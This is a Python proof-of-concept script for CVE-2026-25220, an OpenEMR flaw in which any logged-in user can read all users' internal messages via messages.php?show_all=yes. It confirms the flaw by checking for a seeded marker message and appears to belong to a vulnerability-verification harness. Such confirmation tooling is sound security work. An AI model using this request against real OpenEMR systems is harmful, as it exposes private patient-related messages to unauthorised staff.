#!/usr/bin/env python3
"""
CVE-2026-25220 - OpenEMR < 8.0.0 Message Center cross-user disclosure (read/confirm only)

interface/main/messages/messages.php passes the GET parameter show_all straight to
getPnotesByUser($active, $show_all, ...). When show_all=yes the WHERE clause matches
assigned_to LIKE '_%' (ALL users), with NO admin ACL check on the data fetch (the
admin/super check only hides the "Show All" link). Any authenticated user can read every
user's internal messages via messages.php?show_all=yes.

Tested as the LOW-PRIV user. Confirm (read-only): a Stage-0 admin-owned message with the
unique title 'AMNDRLEAKx7' (owner != low-priv) is INVISIBLE under show_all=no but VISIBLE
under show_all=yes, proving the cross-user boundary bypass.

Canonical AMENDER interface: --target --user --password --site --probe-file
Exit: 0 confirmed, 2 not confirmed, 3 env/connection error.
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    from _amender_lib import session_login
    import requests
except ImportError:
    sys.exit(3)

ENDPOINT = "/interface/main/messages/messages.php"
MARKER = "AMNDRLEAKx7"


def fetch(sess, base, site, show_all):
    try:
        return sess.get(base + ENDPOINT, params={"show_all": show_all, "site": site},
                        timeout=20, verify=False).text
    except requests.RequestException:
        return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    args, _ = ap.parse_known_args()

    base = args.target.rstrip("/")
    sess = session_login(base, args.site, args.user, args.password)
    if sess is None:
        print("[-] Login failed - check credentials/site.")
        return 2

    own = fetch(sess, base, args.site, "no")
    allm = fetch(sess, base, args.site, "yes")
    if own is None or allm is None:
        print("[-] Request failed.")
        return 2

    in_own = MARKER in own
    in_all = MARKER in allm
    if in_all and not in_own:
        print("[+] CVE-2026-25220 CONFIRMED - cross-user message disclosure via show_all=yes.")
        print("[+] Low-priv user '%s' reads another user's message '%s' only under show_all=yes."
              % (args.user, MARKER))
        return 0
    if not in_all and not in_own:
        print("[-] Not confirmed: marker message '%s' not present (seed missing?)." % MARKER)
    else:
        print("[-] Not confirmed (no differential): own=%s all=%s" % (in_own, in_all))
    return 2


if __name__ == "__main__":
    sys.exit(main())
